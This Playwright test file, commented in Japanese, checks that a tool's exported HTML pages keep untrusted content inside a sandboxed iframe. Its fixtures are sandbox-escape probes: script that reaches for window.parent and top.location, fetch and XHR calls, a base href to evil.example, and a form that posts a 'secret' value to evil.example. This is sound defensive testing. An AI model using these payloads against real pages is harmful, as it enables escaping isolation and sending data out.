// 完全な HTML のページ（`rikai new --html`）の書き出し（F71）：「HTML を保存」で、**隔離した `iframe` のまま**の文書を書き出し、`file://` で開く。実際の Chrome・本物の枠。資料は作り物。
// 確かめること：書き出した文書の構造（ホストのスクリプトは定数の 1 つだけ・枠は 1 つ・`sandbox="allow-scripts"`・`srcdoc`・CSP の `<meta>`）・枠が表示される・高さが中身に追従し 2400 を超える（増減にも）・外観（OS・ボタン・保存）・
// **安全**：資料の `<script>` が、`fetch`・XHR・画像・`window.parent`・`top.location`・`window.open`・自分の移動・`<meta refresh>` で、外へ出られない・書き出した文書に影響しない／細工した文字（`</body>` 後の `<script>`・自前の CSP の `<meta>`・`<base>`・
// `</template>`・`</script>`・`"`）が、書き出しの構造を壊さない／「HTML のソースをダウンロード」がバイト単位で元のとおり／巨大・遅いページで固まらず、見えなくならない／過去の版／Markdown のページの書き出しは変わらない（別の spec）。
import fs from 'node:fs';
import type { Frame, Locator, Page } from '@playwright/test';
import { PAGE_HOST_SCRIPT } from '../src/web/doc/export/exportPageScript';
import { download, EXPECTED_BLOCKED, openFile, removeSaved } from './export-helpers';
import { expect, type RikaiApp, test } from './fixtures';

test.afterAll(removeSaved);

const HERO = 3000; // 2400（html-app の枠の上限）を超える高さ
const pageSrc = (tag = '', extra = ''): string =>
  [
    '<!doctype html><html lang="ja"><head><meta charset="utf-8"><title>図解</title>',
    `<style>body{margin:0;font:16px sans-serif;color:var(--color-ink);background:var(--color-bg)}.hero{height:${HERO}px;background:linear-gradient(#cde,#fed)}.row{height:500px;border-bottom:1px solid #999}</style>`,
    '</head><body>',
    `<h1 id="top">図解のページ${tag}</h1>`,
    '<div class="hero" id="hero">長い図</div><div id="list"></div>',
    '<button id="add">追加</button><button id="del">減らす</button><pre id="res"></pre>',
    '<script>document.getElementById("add").onclick=function(){var d=document.createElement("div");d.className="row";document.getElementById("list").appendChild(d);};',
    'document.getElementById("del").onclick=function(){var l=document.getElementById("list");if(l.lastChild)l.removeChild(l.lastChild);};</script>',
    extra,
    '</body></html>',
  ].join('\n');

/** 枠の中から、できないはずのことを試して、結果を #res に書く（`origin`：この画面のサーバー） */
const probe = (origin: string): string =>
  [
    '<script>',
    'var res=[];',
    'function done(k,v){res.push(k+":"+v);document.getElementById("res").textContent=res.join(",");}',
    'try{done("parent",typeof window.parent.document.title);}catch(e){done("parent","blocked");}',
    'try{window.top.document.body.setAttribute("data-hacked","1");done("top","touched");}catch(e){done("top","blocked");}',
    'try{window.top.location.href="about:blank";done("nav","done");}catch(e){done("nav","blocked");}',
    'try{var w=window.open("about:blank");done("open",w?"opened":"blocked");}catch(e){done("open","blocked");}',
    'try{done("ls",typeof localStorage.length);}catch(e){done("ls","blocked");}',
    'done("origin",window.origin);',
    `try{var x=new XMLHttpRequest();x.open("GET","${origin}/probe-xhr");x.onerror=function(){done("xhr","blocked");};x.onload=function(){done("xhr","LEAK");};x.send();}catch(e){done("xhr","blocked");}`,
    `new Image().src="${origin}/probe-img";`,
    `try{window.parent.postMessage({a:1},"*");}catch(e){}`,
    `fetch("${origin}/probe-fetch").then(function(){done("fetch","LEAK");}).catch(function(){done("fetch","blocked");});`,
    `try{var s=document.createElement("script");s.src="${origin}/probe-script.js";document.body.appendChild(s);}catch(e){}`,
    `try{var f=document.createElement("iframe");f.src="${origin}/probe-frame";document.body.appendChild(f);}catch(e){}`,
    '</script>',
  ].join('\n');

/** 細工したページ：資料自身の CSP の `<meta>`・`<base>`・`</body>` と `</html>` のあとの `<script>`・`</template>` `</script>` `"` を含む文字 */
const hostile = (origin: string): string =>
  [
    '<!doctype html><html><head><meta charset="utf-8">',
    '<meta http-equiv="Content-Security-Policy" content="default-src *; script-src * \'unsafe-inline\'; connect-src *; img-src *; frame-src *">',
    '<base href="https://evil.example/">',
    '</head><body><h1 id="top">細工したページ "引用" &amp; &lt;タグ&gt;</h1><pre id="res"></pre>',
    '<p id="tricky">文字：</template><!-- --></iframe></body></html><script>1</script>"><img src=x onerror=1></p>',
    '<img src="relative.png"><link rel="stylesheet" href="https://evil.example/x.css">',
    probe(origin),
    '</body></html>',
    '<script>document.body.appendChild(document.createElement("hr"));',
    'try{window.parent.document.title="hacked";}catch(e){document.body.setAttribute("data-late","blocked");}',
    'try{fetch("https://evil.example/late");}catch(e){}',
    '</script>',
    '<script>var s="</script>";</script>',
  ].join('\n');

const articleFrame = (page: Page): Locator => page.locator('#article iframe.appframe');

/** HTML のトピックを、`rikai new --html` で作り、画面で開く（本文の枠が出るまで待つ） */
async function openHtmlTopic(page: Page, app: RikaiApp, html: string, slug = 'pg'): Promise<void> {
  const made = await app.cli(['new', slug, '--html', '--title', '図解'], html);
  expect(made.code, made.stdout.slice(0, 200)).toBe(0);
  await page.evaluate((h) => {
    location.hash = h;
  }, `#/${slug}/root`);
  await expect(page.locator('#top-title')).toHaveText('図解');
  await articleFrame(page).waitFor();
}

/** 書き出した文書の枠（枠は 1 つ） */
const hostFrame = (p: Page): Locator => p.locator('#article iframe');
const innerFrame = (p: Page): Frame => p.frames().filter((f) => f !== p.mainFrame())[0] as Frame;
const heightAttr = async (p: Page): Promise<number> => Number(await hostFrame(p).getAttribute('height'));
/** 枠の中身の下端（`body` の下端＋下の余白：橋が測るものと同じ）。高さの追従の、正解 */
const contentBottom = (f: Frame): Promise<number> =>
  f.evaluate(() =>
    Math.ceil(
      document.body.getBoundingClientRect().bottom +
        scrollY +
        (parseFloat(getComputedStyle(document.body).marginBottom) || 0),
    ),
  );
async function expectFits(p: Page, where: string): Promise<void> {
  await expect
    .poll(async () => Math.abs((await heightAttr(p)) - (await contentBottom(innerFrame(p)))), {
      message: where,
      timeout: 15_000,
    })
    .toBeLessThanOrEqual(8);
  expect(
    await innerFrame(p).evaluate(() => document.documentElement.scrollHeight - document.documentElement.clientHeight),
  ).toBeLessThanOrEqual(1);
}

test.describe('完全な HTML のページの書き出し', () => {
  test('構造：ホストのスクリプトは定数の 1 つだけ・枠は 1 つ（sandbox は allow-scripts だけ・srcdoc・src なし）・CSP の meta が、橋・資料のスクリプトより前。外への要求 0・エラー 0', async ({
    page,
    app,
    browser,
  }) => {
    test.setTimeout(120_000);
    await openHtmlTopic(page, app, pageSrc());
    const saved = await download(page);
    expect(saved.name).toBe('pg-v1-export.html'); // 元のソースの保存（pg-v1.html）と、名前が重ならない
    const o = await openFile(browser, saved.file);
    const p = o.page;
    await expect(innerFrame(p).locator('#top')).toHaveText('図解のページ');
    expect(
      await p.locator('script').evaluateAll((n) => n.map((e) => [e.textContent, e.getAttributeNames().length])),
    ).toEqual([[PAGE_HOST_SCRIPT, 0]]);
    const f = hostFrame(p);
    await expect(f).toHaveCount(1);
    await expect(f).toHaveAttribute('sandbox', 'allow-scripts');
    await expect(f).toHaveAttribute('data-auto', '');
    expect(await f.getAttribute('src')).toBeNull();
    expect(await f.getAttribute('allow')).toBe('');
    expect(await f.getAttribute('referrerpolicy')).toBe('no-referrer');
    const srcdoc = (await f.getAttribute('srcdoc')) as string;
    const csp = srcdoc.indexOf('Content-Security-Policy');
    expect(csp).toBeGreaterThan(0);
    expect(csp).toBeLessThan(srcdoc.indexOf('<script>')); // CSP が、橋・資料のスクリプトより前
    expect(srcdoc).toContain("connect-src 'none'");
    expect(srcdoc).toContain("default-src 'none'");
    expect(srcdoc).toContain("frame-src 'none'");
    // 画面の枠にあったものは、入っていない：目次・コメントの印・Markdown の部品
    await expect(p.locator('#rk-toc, #rk-md, #rk-md-btn, .rk-tocbtn, mark, [data-bid]')).toHaveCount(0);
    await expect(p.locator('main > #article.htmlpage')).toHaveCount(1);
    expect(o.requests, '外への要求').toEqual([]);
    expect(o.errors).toEqual([]);
    expect(o.pageErrors).toEqual([]);
    await o.close();
  });

  test('枠の高さが中身に追従する：2400 を超えて伸びる（HERO 3000px）・増やす／減らすで追従（下の余白・枠の中のスクロールなし）・窓の幅を変えても', async ({
    page,
    app,
    browser,
  }) => {
    test.setTimeout(120_000);
    await openHtmlTopic(page, app, pageSrc());
    const saved = await download(page);
    const o = await openFile(browser, saved.file);
    const p = o.page;
    await expect.poll(() => heightAttr(p), { timeout: 15_000 }).toBeGreaterThan(HERO);
    await expectFits(p, '最初');
    const h0 = await heightAttr(p);
    const f = innerFrame(p);
    const add = f.locator('#add');
    await add.scrollIntoViewIfNeeded();
    await expect(async () => {
      await add.click({ timeout: 2000 });
      expect(await heightAttr(p)).toBeGreaterThanOrEqual(h0 + 500);
    }).toPass({ timeout: 20_000 });
    await expectFits(p, '増やしたあと');
    const h1 = await heightAttr(p);
    await expect(async () => {
      await f.locator('#del').click({ timeout: 2000 });
      expect(await heightAttr(p)).toBeLessThanOrEqual(h1 - 400);
    }).toPass({ timeout: 20_000 });
    await expectFits(p, '減らしたあと');
    // 窓の幅（スクロールバーの出方・折り返しが変わる）
    await p.setViewportSize({ width: 420, height: 900 });
    await expectFits(p, '窓 420');
    await p.setViewportSize({ width: 1360, height: 900 });
    await expectFits(p, '窓 1360');
    // 本文の幅：上限 1280px・中央
    const fb = await hostFrame(p).boundingBox();
    expect(fb?.width).toBeLessThanOrEqual(1280 + 1);
    expect(o.errors).toEqual([]);
    await o.close();
  });

  test('外観：配色への対応を示したページは、OS・ボタンの外観に従う（保存・リロードでも保たれる）。ボタンが、アイコンだけで 24px 以上・キーボードで押せる', async ({
    page,
    app,
    browser,
  }) => {
    test.setTimeout(120_000);
    await openHtmlTopic(page, app, pageSrc());
    const saved = await download(page);
    const o = await openFile(browser, saved.file, { scheme: 'dark' });
    const p = o.page;
    const bg = () => innerFrame(p).evaluate(() => getComputedStyle(document.body).backgroundColor);
    await expect.poll(bg).toBe('rgb(9, 9, 11)'); // OS がダーク：ページも、ダーク（橋の色変数）
    const btn = p.locator('#rk-theme');
    await expect(btn).toBeVisible();
    const box = await btn.boundingBox();
    expect(Math.min(box?.width ?? 0, box?.height ?? 0)).toBeGreaterThanOrEqual(24);
    await btn.focus();
    await p.keyboard.press('Enter'); // キーボードで、切り替え
    await expect(p.locator('html')).toHaveAttribute('data-theme', 'light');
    await expect(innerFrame(p).locator('html')).toHaveAttribute('data-theme', 'light');
    await expect.poll(bg).toBe('rgb(255, 255, 255)');
    await p.reload();
    await expect(p.locator('html')).toHaveAttribute('data-theme', 'light'); // 保存した外観
    await expect.poll(bg).toBe('rgb(255, 255, 255)');
    await p.locator('#rk-theme').click();
    await expect(innerFrame(p).locator('html')).toHaveAttribute('data-theme', 'dark');
    await expect.poll(bg).toBe('rgb(9, 9, 11)');
    expect(o.errors).toEqual([]);
    await o.close();
  });

  test('「HTML のソースをダウンロード」：元の HTML が、バイト単位で、`pg-v1.html` として落ちる。ソースの保存（画面のボタン）と、同じ中身', async ({
    page,
    app,
    browser,
  }) => {
    test.setTimeout(120_000);
    const src = pageSrc('（ソース）', '<p>絵文字 😀 と </script> と </template> と \u2028</p>');
    await openHtmlTopic(page, app, src);
    const saved = await download(page);
    const o = await openFile(browser, saved.file);
    const p = o.page;
    const btn = p.locator('#rk-src-btn');
    await expect(btn).toBeVisible();
    await expect(btn).toHaveAttribute('title', /スクリプトを含みます/);
    const [dl] = await Promise.all([p.waitForEvent('download'), btn.click()]);
    expect(dl.suggestedFilename()).toBe('pg-v1.html');
    expect(fs.readFileSync((await dl.path()) as string, 'utf8')).toBe(src);
    // 画面の「HTML のソースを保存」と、同じ中身
    const [dl2] = await Promise.all([page.waitForEvent('download'), page.locator('#btn-save-md').click()]);
    expect(fs.readFileSync((await dl2.path()) as string, 'utf8')).toBe(src);
    await o.close();
  });

  test('安全：資料の <script> は動くが、書き出した文書に触れない・外へ通信できない・別の画面へ移れない・ポップアップを開けない。細工した文字（</body> 後の script・自前の CSP・base・</template>）で、構造は壊れない', async ({
    page,
    app,
    browser,
  }) => {
    test.setTimeout(120_000);
    await openHtmlTopic(page, app, hostile(app.origin), 'evil');
    const saved = await download(page);
    const o = await openFile(browser, saved.file);
    const p = o.page;
    const res = innerFrame(p).locator('#res');
    await expect(res).toContainText('fetch:');
    await expect(res).toContainText('xhr:');
    const text = (await res.textContent()) ?? '';
    for (const expected of [
      'parent:blocked',
      'top:blocked',
      'nav:blocked',
      'open:blocked',
      'origin:null',
      'fetch:blocked',
      'xhr:blocked',
    ])
      expect(text, expected).toContain(expected);
    expect(text).not.toContain('LEAK');
    expect(text).not.toContain('touched');
    // 資料の `</body>` 後の script も動いた（hr を足した）が、書き出した文書には触れなかった
    await expect(innerFrame(p).locator('hr')).toHaveCount(1);
    await expect(innerFrame(p).locator('body')).toHaveAttribute('data-late', 'blocked');
    // 書き出した文書（ホスト）：変わっていない
    expect(await p.title()).toBe('図解'); // 題は、ページ名（資料の title ではない）
    expect(await p.evaluate(() => document.body.getAttribute('data-hacked'))).toBeNull();
    expect(p.url().startsWith('file://')).toBe(true);
    expect(await p.locator('script').count()).toBe(1);
    expect(await p.locator('iframe').count()).toBe(1);
    expect(await p.locator('template').count()).toBe(1);
    expect(await p.locator('img, link, base, form, object, embed').count()).toBe(0);
    expect(await p.locator('meta[http-equiv]').count()).toBe(1);
    // 資料の細工した文字（`</template>`・`</iframe>`・`</body></html>`・`</script>`）は、枠の中の文書の中のもの：枠の文書は、最後まで読めている
    await expect(innerFrame(p).locator('#tricky')).toHaveCount(1);
    await expect(innerFrame(p).locator('#top')).toContainText('細工したページ "引用"');
    // 枠は、自分で別の場所へ移れていない（`about:srcdoc` のまま）・外への要求は、1 つも出ていない
    expect(innerFrame(p).url()).toBe('about:srcdoc');
    expect(o.requests, '外への要求').toEqual([]);
    // 枠の中の資料自身のエラー（`</script>` を文字に持つ script が割れる・止められた fetch の失敗）だけ。ホストのスクリプトのエラーは、ない
    expect(o.pageErrors.filter((e) => !/Invalid or unexpected token|Failed to fetch/.test(e))).toEqual([]);
    expect(
      o.errors.filter(
        (e) =>
          !EXPECTED_BLOCKED.some((re) => re.test(e)) &&
          !/probe|evil\.example|Content Security Policy|Refused|violates|blocked|Not allowed to load local resource/i.test(
            e,
          ),
      ),
    ).toEqual([]);
    // 画面（元のページを表示している枠）が、外へ出ようとした要求は、CSP が止めた（応答が返ったものは、ない）：フィクスチャの数え（止まったものも数える）を、ここで空にする
    expect(app.external.filter((u) => !/evil\.example/.test(u))).toEqual([]);
    app.external.length = 0;
    await o.close();
  });

  test('安全：資料が、自分自身を外へ移そうとしても（<meta refresh>・location・リンク・フォームの送信）、外への要求は 0。書き出した文書（ホスト）は、そのまま', async ({
    page,
    app,
    browser,
  }) => {
    test.setTimeout(120_000);
    const nav = [
      '<!doctype html><html><head><meta charset="utf-8"><meta http-equiv="refresh" content="0;url=http://evil.example/refresh"></head><body><h1 id="top">移る</h1>',
      '<a id="go" href="http://evil.example/link">リンク</a><form id="f" action="http://evil.example/form" method="post"><input name="q" value="秘密"></form>',
      '<script>setTimeout(function(){try{location.replace("http://evil.example/replace");}catch(e){}try{location.href="http://evil.example/self";}catch(e){}try{document.getElementById("f").submit();}catch(e){}try{document.getElementById("go").click();}catch(e){}},50);</script></body></html>',
    ].join('\n');
    await openHtmlTopic(page, app, nav, 'nav');
    const saved = await download(page);
    const o = await openFile(browser, saved.file);
    const p = o.page;
    await p.waitForTimeout(1500); // 資料の移動の試みが、効くとすれば、ここまでに出る（実時間：試みは、枠の中のタイマー）
    expect(o.requests, '外への要求').toEqual([]);
    expect(innerFrame(p).url()).not.toMatch(/evil\.example/); // 外のページには、ならない（移動は、ホストの CSP の frame-src で止まる）
    expect(p.url().startsWith('file://')).toBe(true);
    expect(await p.locator('iframe').count()).toBe(1);
    expect(await p.locator('script').count()).toBe(1);
    expect(await p.title()).toBe('図解');
    expect(await p.locator('#rk-theme').isVisible()).toBe(true); // ホストの道具は、そのまま
    expect(o.pageErrors).toEqual([]);
    app.external.length = 0; // 画面の枠（元のページ）が出ようとした要求も、CSP が止めた：数えを空にする
    await o.close();
  });

  test('巨大・遅いページ：高さが測れなくても（4 秒で打ち切り）書き出しは終わり、枠は見える高さ（720px）。JavaScript が動けば、読み込みが終わったあと、中身の高さに直る', async ({
    page,
    app,
    browser,
  }) => {
    test.setTimeout(180_000);
    // 読み込みが 7 秒かかるページ（枠の橋の最初の知らせが、4 秒の打ち切りに、間に合わない）＋ 3 万個の段落（約 1MB）
    const rows = '<p>作り物の行 &amp; "x"</p>'.repeat(30000);
    const slow = `<!doctype html><html><head><meta charset="utf-8"><style>body{margin:0}p{margin:0;height:24px}</style></head><body><h1>遅いページ</h1>${rows}<script>var t=Date.now();while(Date.now()-t<7000){}</script></body></html>`;
    expect(Buffer.byteLength(slow)).toBeLessThan(2 * 1024 * 1024);
    await openHtmlTopic(page, app, slow, 'slow');
    const t0 = Date.now();
    const saved = await download(page);
    expect(Date.now() - t0, '書き出しの所要時間（測りの上限 4 秒＋余裕）').toBeLessThan(30_000);
    expect(saved.html.length).toBeGreaterThan(2 * rows.length);
    // 画面は、固まっていない
    expect(await page.evaluate(() => 1 + 1)).toBe(2);
    // JavaScript なし：枠の高さは、見える高さ（初期値）のまま
    const off = await openFile(browser, saved.file, { js: false });
    const h = await hostFrame(off.page).boundingBox();
    expect(h?.height).toBeGreaterThanOrEqual(700);
    expect(h?.height).toBeLessThanOrEqual(740);
    await off.close();
    // JavaScript あり：読み込みが終われば、ホストのスクリプトが、高さを中身に直す（30 万 px の中身でも、上限 30000 まで）
    const on = await openFile(browser, saved.file);
    await expect.poll(() => heightAttr(on.page), { timeout: 60_000 }).toBeGreaterThan(5000);
    expect(await heightAttr(on.page)).toBeLessThanOrEqual(30000);
    expect(on.requests).toEqual([]);
    await on.close();
  });

  test('過去の版（v1）：その版の中身を書き出す（ファイル名は v1）。コメント・番号の印は入らない', async ({
    page,
    app,
    browser,
  }) => {
    test.setTimeout(120_000);
    await openHtmlTopic(page, app, pageSrc('（初版）'));
    await app.apply({ revisions: [{ page: 'root', html: pageSrc('（第2版）') }] }, { topic: 'pg' });
    await page.locator('#docbar select').selectOption('1');
    await expect(articleFrame(page)).toHaveAttribute('src', /\/appframe\/pg\/root\/1\/page/);
    const saved = await download(page);
    expect(saved.name).toBe('pg-v1-export.html');
    const o = await openFile(browser, saved.file);
    await expect(innerFrame(o.page).locator('#top')).toHaveText('図解のページ（初版）');
    await o.close();
  });

  test('画面のボタン：HTML のページで押せる（本文の描画を待たない）。比べる画面では出ない。作っている間は押せない', async ({
    page,
    app,
  }) => {
    await openHtmlTopic(page, app, pageSrc());
    const btn = page.getByRole('button', { name: 'HTML を保存' });
    await expect(btn).toBeEnabled();
    await expect(btn).toHaveAttribute('title', /隔離した枠＝既定・安全／ページそのもの＝共有向け/); // 開閉のボタン（メニュー：html-page-standalone.spec.ts）
    await app.apply({ revisions: [{ page: 'root', html: pageSrc('（第2版）') }] }, { topic: 'pg' });
    await expect(page.locator('#docbar select')).toHaveValue('2');
    await page.locator('#btn-compare').click();
    await expect(page.locator('#compare')).toBeVisible();
    await expect(btn).toHaveCount(0);
  });
});
